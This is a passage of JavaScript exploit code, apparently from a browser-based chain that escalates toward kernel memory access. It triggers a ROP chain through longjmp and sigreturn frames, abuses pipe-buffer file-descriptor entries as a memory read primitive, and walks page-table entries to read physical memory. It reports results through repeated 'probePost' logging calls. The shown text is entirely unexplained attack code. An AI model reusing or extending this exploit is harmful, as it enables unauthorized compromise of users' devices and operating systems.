p12shPdR3 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-3', `va=0x${(p12shPdVas[3]||0n).toString(16)}|${p12shPdR3}|k1=${k1Count}`);
if (p12shPdVas.length > 4) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[4]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR4 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-4', `va=0x${(p12shPdVas[4]||0n).toString(16)}|${p12shPdR4}|k1=${k1Count}`);
if (p12shPdVas.length > 5) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[5]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR5 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-5', `va=0x${(p12shPdVas[5]||0n).toString(16)}|${p12shPdR5}|k1=${k1Count}`);
if (p12shPdVas.length > 6) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[6]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR6 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-6', `va=0x${(p12shPdVas[6]||0n).toString(16)}|${p12shPdR6}|k1=${k1Count}`);
if (p12shPdVas.length > 7) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[7]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR7 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-7', `va=0x${(p12shPdVas[7]||0n).toString(16)}|${p12shPdR7}|k1=${k1Count}`);
if (p12shPdVas.length > 8) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[8]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR8 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-8', `va=0x${(p12shPdVas[8]||0n).toString(16)}|${p12shPdR8}|k1=${k1Count}`);
if (p12shPdVas.length > 9) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[9]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR9 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-9', `va=0x${(p12shPdVas[9]||0n).toString(16)}|${p12shPdR9}|k1=${k1Count}`);
if (p12shPdVas.length > 10) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[10]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR10 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-10', `va=0x${(p12shPdVas[10]||0n).toString(16)}|${p12shPdR10}|k1=${k1Count}`);
if (p12shPdVas.length > 11) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[11]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR11 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-11', `va=0x${(p12shPdVas[11]||0n).toString(16)}|${p12shPdR11}|k1=${k1Count}`);
if (p12shPdVas.length > 12) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[12]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR12 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-12', `va=0x${(p12shPdVas[12]||0n).toString(16)}|${p12shPdR12}|k1=${k1Count}`);
if (p12shPdVas.length > 13) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shPdVas[13]);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x12000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shPdR13 = p12shRangeStr(0x12000);
}
probePost('p12sh-pd-13', `va=0x${(p12shPdVas[13]||0n).toString(16)}|${p12shPdR13}|k1=${k1Count}`);
if (false) {
const p12shFmt = (base, n) => {
let h = '', a = '';
for (let i = 0; i < n; i++) {
const b = stage_view.getUint8(base + i);
h += b.toString(16).padStart(2, '0');
a += (b >= 32 && b < 127) ? String.fromCharCode(b) : '.';
}
return `hex=${h}|asc=${a}`;
};
const p12shCandPdA = p12shDmap + (p12fdReadQ(0x11000 + 256 * 8) & P12_PTE_ADDR_MASK);
const p12shCandPdB = p12shDmap + (p12fdReadQ(0x11000 + 257 * 8) & P12_PTE_ADDR_MASK);
const p12shCandPdC = p12shDmap + (p12fdReadQ(0x11000 + 72 * 8) & P12_PTE_ADDR_MASK);
let p12shCandAPd = 0n, p12shCandAPt = 0n, p12shCandAPhys = 0n;
let p12shCandBPd = 0n, p12shCandBPt = 0n, p12shCandBPhys = 0n;
let p12shCandCPd = 0n, p12shCandCPt = 0n, p12shCandCPhys = 0n;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shCandPdA);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCandAPd = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shDmap + (p12shCandAPd & P12_PTE_ADDR_MASK));
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCandAPt = p12fdReadQ(p12rtOut);
p12shCandAPhys = p12shDmap + (p12shCandAPd & P12_PTE_2M_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shCandAPhys);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sh-cand-A', `va=0x4000000000|pd=0x${p12shCandAPd.toString(16)}|pt=0x${p12shCandAPt.toString(16)}|phys=0x${p12shCandAPhys.toString(16)}|${p12shFmt(p12rtOut, 32)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shCandPdB);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCandBPd = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shDmap + (p12shCandBPd & P12_PTE_ADDR_MASK));
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCandBPt = p12fdReadQ(p12rtOut);
p12shCandBPhys = p12shDmap + (p12shCandBPd & P12_PTE_2M_MASK);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shCandBPhys);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12sh-cand-B', `va=0x4040000000|pd=0x${p12shCandBPd.toString(16)}|pt=0x${p12shCandBPt.toString(16)}|phys=0x${p12shCandBPhys.toString(16)}|${p12shFmt(p12rtOut, 32)}|k1=${k1Count}`);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shCandPdC);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12shCandCPd = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12shDmap + (p12shCandCPd & P12_PTE_ADDR_MASK));
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
